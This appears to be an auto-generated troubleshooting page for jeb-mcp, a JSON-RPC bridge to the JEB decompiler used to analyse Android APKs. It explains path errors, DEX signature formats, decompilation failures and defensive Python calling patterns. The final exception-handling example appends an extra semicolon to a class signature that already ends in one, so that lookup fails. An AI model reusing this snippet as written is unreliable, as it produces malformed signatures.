**Sources:** [jeb-mcp/src/jeb_mcp/MCP.py:163-257](), [jeb-mcp/src/jeb_mcp/MCP.py:91-151]()

---

## File Path Errors

### Symptom: File Not Found Exception

The most common error occurs when an invalid or non-existent file path is provided to any API method.

**Error Message:**
```
Exception: File not found: /path/to/nonexistent.apk
```

**Root Cause:**

The `getOrLoadApk()` function checks file existence before attempting to load:

[jeb-mcp/src/jeb_mcp/MCP.py:368-369]()

**Solutions:**

1. **Verify absolute paths:** All API methods require fully-qualified absolute paths, not relative paths
2. **Check file permissions:** Ensure the file is readable by the JEB process
3. **Verify file extension:** The file should be a valid APK, DEX, or JAR file that JEB can process

**Example Valid Paths:**
```
✓ /home/user/samples/app.apk
✓ C:\Users\analyst\Downloads\malware.apk
✗ ./local.apk (relative path)
✗ ~/samples/app.apk (unexpanded tilde)
```

**Sources:** [jeb-mcp/src/jeb_mcp/MCP.py:361-404]()

---

## Signature Format Errors

### Understanding Java-Style Internal Addresses

All class/method/field lookup operations require **Java-style internal addresses** as defined by the Dalvik/DEX specification. Incorrect signature format is the most common cause of "entity not found" errors.

```mermaid
graph LR
    Package["Package<br/>Lcom/abc/"]
    Type["Type/Class<br/>Lcom/abc/Foo;"]
    Method["Method<br/>Lcom/abc/Foo;->bar(I[JLjava/lang/String;)V"]
    Field["Field<br/>Lcom/abc/Foo;->flag1:Z"]
    
    Package -->|Add class name + semicolon| Type
    Type -->|Add arrow + method name + params + return| Method
    Type -->|Add arrow + field name + colon + type| Field
```

### Signature Component Reference

| Component | Format | Example | Notes |
|-----------|--------|---------|-------|
| Package | `Lpackage/path/` | `Lcom/example/app/` | Starts with `L`, ends with `/`, no semicolon |
| Class | `Lpackage/path/ClassName;` | `Lcom/example/app/MainActivity;` | Starts with `L`, ends with `;` |
| Method | `Lclass;->methodName(params)returnType` | `Lcom/example/Foo;->bar(ILjava/lang/String;)V` | Arrow is `->`, not `.` or `::` |
| Field | `Lclass;->fieldName:type` | `Lcom/example/Foo;->count:I` | Uses `:` separator, not `=` |

### Type Descriptors

| Java Type | Descriptor | Example Full Signature |
|-----------|------------|------------------------|
| `void` | `V` | `Lfoo/Bar;->method()V` |
| `int` | `I` | `Lfoo/Bar;->getValue()I` |
| `boolean` | `Z` | `Lfoo/Bar;->flag:Z` |
| `String` | `Ljava/lang/String;` | `Lfoo/Bar;->name:Ljava/lang/String;` |
| `int[]` | `[I` | `Lfoo/Bar;->getArray()[I` |
| `Object[][]` | `[[Ljava/lang/Object;` | `Lfoo/Bar;->matrix:[[Ljava/lang/Object;` |

### Common Signature Mistakes

```
❌ com.example.MainActivity (Java dot notation)
✓ Lcom/example/MainActivity; (DEX format)

❌ Lcom/example/Foo.bar(String)void (Java syntax)
✓ Lcom/example/Foo;->bar(Ljava/lang/String;)V (DEX format)

❌ Lcom/example/Foo;->count (missing type descriptor)
✓ Lcom/example/Foo;->count:I (complete field signature)

❌ Lcom/example/Foo->method()V (missing semicolon before arrow)
✓ Lcom/example/Foo;->method()V (correct)
```

**Sources:** [jeb-mcp/src/jeb_mcp/server_generated.py:74-90](), [jeb-mcp/src/jeb_mcp/server_generated.py:99-117]()

---

## Entity Not Found Errors

### Class Not Found

**Symptom:**
```
[MCP] Class not found: Lcom/example/NonExistent;
```

**Occurs in methods:**
- `get_class_decompiled_code` [jeb-mcp/src/jeb_mcp/MCP.py:580-582]()
- `get_superclass` [jeb-mcp/src/jeb_mcp/MCP.py:669-670]()
- `get_interfaces` [jeb-mcp/src/jeb_mcp/MCP.py:686-687]()
- `get_class_methods` [jeb-mcp/src/jeb_mcp/MCP.py:708-709]()
- `get_class_fields` [jeb-mcp/src/jeb_mcp/MCP.py:731-732]()
- `rename_class_name` [jeb-mcp/src/jeb_mcp/MCP.py:754-755]()

**Behavior:** Returns `None` to the client

**Common Causes:**

1. **Obfuscated class names:** The class may have been renamed during obfuscation
2. **Inner class syntax:** Use `Lcom/example/Outer$Inner;` not `Lcom/example/Outer.Inner;`
3. **Case sensitivity:** Java class names are case-sensitive
4. **Dynamic loading:** Class may not be present in the DEX file

**Debugging Strategy:**

Use `get_class_methods` or `get_all_exported_activities` to enumerate available classes first:

```python
# Step 1: Get all exported activities (these definitely exist)
activities = get_all_exported_activities("/path/to/app.apk")

# Step 2: Use an activity's class signature
if activities:
    code = get_class_decompiled_code("/path/to/app.apk", activities[0])
```

**Sources:** [jeb-mcp/src/jeb_mcp/MCP.py:562-594](), [jeb-mcp/src/jeb_mcp/MCP.py:658-695]()

### Method Not Found

**Symptom:**
```
[MCP] Class not found: Lcom/example/Foo;->nonExistentMethod()V
```
or
```
Exception: Method not found: Lcom/example/Foo;->bar()V
```

**Occurs in methods:**
- `get_method_decompiled_code` [jeb-mcp/src/jeb_mcp/MCP.py:549-551]() - returns `None`
- `get_method_callers` [jeb-mcp/src/jeb_mcp/MCP.py:613-614]() - raises `Exception`
- `get_method_overrides` [jeb-mcp/src/jeb_mcp/MCP.py:646-647]() - raises `Exception`

**Behavior:** Either returns `None` or raises an exception depending on the method

**Common Causes:**

1. **Wrong parameter types:** `(I)V` vs `(Ljava/lang/Integer;)V` are different
2. **Missing return type:** Must include return type even for void methods
3. **Method overloading:** Multiple methods with same name but different signatures
4. **Inherited methods:** Method may be defined in superclass

**Debugging Strategy:**

```python
# Step 1: Get all methods for the class
methods = get_class_methods("/path/to/app.apk", "Lcom/example/Foo;")

# Step 2: Find the exact signature
# methods returns list like:
# ["Lcom/example/Foo;->bar(I)V", "Lcom/example/Foo;->baz()Ljava/lang/String;"]

# Step 3: Use the exact signature from the list
code = get_method_decompiled_code("/path/to/app.apk", methods[0])
```

**Sources:** [jeb-mcp/src/jeb_mcp/MCP.py:525-559](), [jeb-mcp/src/jeb_mcp/MCP.py:597-656]()

---

## Decompilation Errors

### Failed Decompilation

**Symptom:**
```
Failed decompiling method
Failed decompiling class: Lcom/example/Foo;
```

**Occurs in:**
- `get_method_decompiled_code` [jeb-mcp/src/jeb_mcp/MCP.py:553-555]()
- `get_class_decompiled_code` [jeb-mcp/src/jeb_mcp/MCP.py:589-591]()

**Behavior:** Prints error message and returns `None` (does not raise exception)

```mermaid
graph TB
    Method["get_method_decompiled_code()"]
    GetMethod["codeUnit.getMethod(signature)"]
    GetDecompiler["DecompilerHelper.getDecompiler()"]
    Decompile["decomp.decompileMethod()"]
    GetText["decomp.getDecompiledMethodText()"]
    
    Method --> GetMethod
    GetMethod --> MethodExists{Method<br/>exists?}
    MethodExists -->|No| ReturnNone1["Print 'Method not found'<br/>Return None"]
    MethodExists -->|Yes| GetDecompiler
    
    GetDecompiler --> DecompilerOK{Decompiler<br/>available?}
    DecompilerOK -->|No| ReturnNone2["Print 'Cannot acquire decompiler'<br/>Return None"]
    DecompilerOK -->|Yes| Decompile
    
    Decompile --> DecompileOK{Decompile<br/>success?}
    DecompileOK -->|No| ReturnNone3["Print 'Failed decompiling method'<br/>Return None"]
    DecompileOK -->|Yes| GetText
    
    GetText --> Return["Return decompiled text"]
```

**Root Causes:**

1. **Native methods:** Cannot decompile native JNI methods
2. **Corrupted bytecode:** Malformed or tampered DEX bytecode
3. **Anti-decompilation techniques:** Obfuscation that breaks decompiler heuristics
4. **Resource exhaustion:** Very large methods may timeout or exhaust memory

**Workaround:**

When decompilation fails, you can still:
1. Get method signature via `get_class_methods()`
2. Analyze call graph via `get_method_callers()` and `get_method_overrides()`
3. Inspect superclass and interfaces via `get_superclass()` and `get_interfaces()`

**Sources:** [jeb-mcp/src/jeb_mcp/MCP.py:525-594]()

---

## Error Response Format

### JSON-RPC Error Structure

When an API call fails, the JEB plugin returns a JSON-RPC 2.0 error response:

```json
{
  "jsonrpc": "2.0",
  "id": 1,
  "error": {
    "code": -32603,
    "message": "Internal error (please report a bug)",
    "data": "Traceback (most recent call last):\n  File ...\n"
  }
}
```

**Fields:**

| Field | Type | Description |
|-------|------|-------------|
| `jsonrpc` | string | Always `"2.0"` |
| `id` | number/string/null | Request ID for correlation |
| `error.code` | integer | Standard or custom error code |
| `error.message` | string | Human-readable error description |
| `error.data` | any | Optional additional info (e.g., stack trace) |

**Sources:** [jeb-mcp/src/jeb_mcp/MCP.py:164-176](), [jeb-mcp/src/jeb_mcp/MCP.py:222-232]()

### Successful Response vs Error Response

```mermaid
graph LR
    Request["Client sends<br/>get_class_methods request"]
    
    Request --> Success{Success?}
    
    Success -->|Yes| SuccessResp["{'jsonrpc': '2.0',<br/>'id': 1,<br/>'result': ['Lcom/Foo;->bar()V']}"]
    
    Success -->|No| ErrorResp["{'jsonrpc': '2.0',<br/>'id': 1,<br/>'error': {'code': -32603, 'message': '...'}}"]
    
    SuccessResp --> SuccessPath["FastMCP returns result<br/>to client"]
    ErrorResp --> ErrorPath["FastMCP extracts error.message<br/>and raises exception"]
```

**Sources:** [jeb-mcp/src/jeb_mcp/MCP.py:202-252]()

---

## Debugging API Failures

### Step 1: Verify Connection

Ensure the FastMCP server can reach the JEB plugin:

```python
# Test basic connectivity
result = ping()  # Should return "pong"

# Or use the dedicated check
check_connection()  # Returns success/failure status
```

If `ping()` fails, see [Connection Issues](#8.1).

**Sources:** [jeb-mcp/src/jeb_mcp/server_generated.py:8-11]()

### Step 2: Validate File Path

```python
import os

filepath = "/path/to/app.apk"
if not os.path.exists(filepath):
    print(f"File does not exist: {filepath}")
elif not os.path.isabs(filepath):
    print(f"Path must be absolute: {filepath}")
else:
    print(f"File path is valid: {filepath}")
```

### Step 3: Test with Known-Good Entities

Start with entities that are guaranteed to exist:

```python
# Get exported activities (these definitely exist in manifest)
activities = get_all_exported_activities(filepath)
print(f"Found {len(activities)} exported activities")

# Try to decompile first activity
if activities:
    activity_code = get_class_decompiled_code(filepath, activities[0])
    if activity_code:
        print("Successfully decompiled activity")
    else:
        print("Decompilation failed")
```

### Step 4: Enumerate Before Accessing

Always enumerate available entities before trying to access them:

```python
# Pattern: List → Verify → Access

# 1. Get list of methods
methods = get_class_methods(filepath, "Lcom/example/Foo;")

# 2. Verify method exists
target_method = "Lcom/example/Foo;->bar()V"
if target_method in methods:
    # 3. Access method
    code = get_method_decompiled_code(filepath, target_method)
else:
    print(f"Method not found. Available methods: {methods}")
```

**Sources:** [jeb-mcp/src/jeb_mcp/MCP.py:697-718](), [jeb-mcp/src/jeb_mcp/MCP.py:720-741]()

### Step 5: Check JEB Plugin Logs

The MCP.py plugin prints diagnostic messages to JEB's console:

```
[MCP] Server started at http://127.0.0.1:16161
[MCP] Class not found: Lcom/example/NonExistent;
Unloading artifact: /path/to/old.apk because queue size limit exceeded
rename class: OldName to NewName
```

These logs appear in JEB Pro's **Log** panel at the bottom of the interface.

**Sources:** [jeb-mcp/src/jeb_mcp/MCP.py:302-306](), [jeb-mcp/src/jeb_mcp/MCP.py:386-390]()

---

## Common Error Scenarios

### Scenario 1: Wrong Activity Signature Format

**Problem:**
```python
# Activity name from manifest: ".MainActivity"
code = get_class_decompiled_code(filepath, ".MainActivity")
# Returns None
```

**Solution:**

Use `get_all_exported_activities()` which normalizes activity names:

```python
# This returns fully-qualified names like:
# "com.example.app.MainActivity"
activities = get_all_exported_activities(filepath)

# Convert to DEX signature format
class_sig = "L" + activities[0].replace(".", "/") + ";"
# Result: "Lcom/example/app/MainActivity;"

code = get_class_decompiled_code(filepath, class_sig)
```

**Sources:** [jeb-mcp/src/jeb_mcp/MCP.py:435-508]()

### Scenario 2: Cache Artifact Limit Exceeded

**Problem:**

When analyzing more than 10 APK files in a single session:

```
Unloading artifact: /path/to/first.apk because queue size limit exceeded
```

**Explanation:**

The plugin maintains a FIFO queue of loaded APKs with `MAX_OPENED_ARTIFACTS = 10`. When the 11th APK is loaded, the oldest is automatically unloaded to prevent memory exhaustion.

[jeb-mcp/src/jeb_mcp/MCP.py:355](), [jeb-mcp/src/jeb_mcp/MCP.py:379-397]()

**Solution:**

If you need to access a previously-unloaded APK, simply call any API method with its path again. The plugin will reload it automatically.

**Sources:** [jeb-mcp/src/jeb_mcp/MCP.py:333-404]()

### Scenario 3: Parameter Type Mismatch

**Problem:**

Passing wrong parameter types to JSON-RPC methods:

```python
# Wrong: passing integer index as string
activity = get_an_exported_activity_by_index(filepath, "0")
# Triggers -32602 Invalid params error
```

**Solution:**

Ensure parameter types match the method signature:

```python
# Correct: pass integer
activity = get_an_exported_activity_by_index(filepath, 0)
```

**Type Validation:**

The `RPCRegistry.dispatch()` method validates parameter types but minimal checking in Python 2.7 version. Type mismatches may cause:
- Error `-32602` if parameter count is wrong [jeb-mcp/src/jeb_mcp/MCP.py:112-117]()
- Error `-32603` if type causes exception in method body [jeb-mcp/src/jeb_mcp/MCP.py:226-232]()

**Sources:** [jeb-mcp/src/jeb_mcp/MCP.py:99-151]()

### Scenario 4: Manifest Parse Failure

**Problem:**

If APK has malformed manifest XML:

```python
manifest = get_manifest(filepath)
activities = get_all_exported_activities(filepath)
# Returns empty list [] even though activities exist
```

**Debugging:**

Check if manifest XML is valid:

```python
manifest = get_manifest(filepath)
if not manifest:
    print("APK has no manifest or is not a valid APK")
else:
    print(f"Manifest length: {len(manifest)} characters")
    # Check if it starts with expected XML
    if not manifest.strip().startswith("<?xml"):
        print("Warning: Manifest may be corrupted")
```

**Sources:** [jeb-mcp/src/jeb_mcp/MCP.py:406-433](), [jeb-mcp/src/jeb_mcp/MCP.py:468-472]()

---

## Error Handling Best Practices

### Defensive API Calls

Always check return values before using them:

```python
# Bad: Assumes success
code = get_method_decompiled_code(filepath, method_sig)
print(code.split("\n")[0])  # May crash if code is None

# Good: Check for None
code = get_method_decompiled_code(filepath, method_sig)
if code is not None:
    print(code.split("\n")[0])
else:
    print(f"Failed to decompile {method_sig}")
```

### Graceful Degradation

When decompilation fails, fall back to signature-based analysis:

```python
def analyze_method(filepath, method_sig):
    # Try decompilation first
    code = get_method_decompiled_code(filepath, method_sig)
    if code:
        return {"decompiled": True, "code": code}
    
    # Fall back to call graph analysis
    callers = get_method_callers(filepath, method_sig)
    overrides = get_method_overrides(filepath, method_sig)
    
    return {
        "decompiled": False,
        "callers": callers,
        "overrides": overrides
    }
```

### Exception Handling Pattern

```python
try:
    result = get_method_callers(filepath, method_sig)
except Exception as e:
    if "Method not found" in str(e):
        print(f"Method does not exist: {method_sig}")
        # Try to get available methods
        class_sig = method_sig.split("->")[0] + ";"
        methods = get_class_methods(filepath, class_sig)
        print(f"Available methods: {methods}")
    else:
        print(f"Unexpected error: {e}")
```

**Sources:** [jeb-mcp/src/jeb_mcp/MCP.py:226-232]()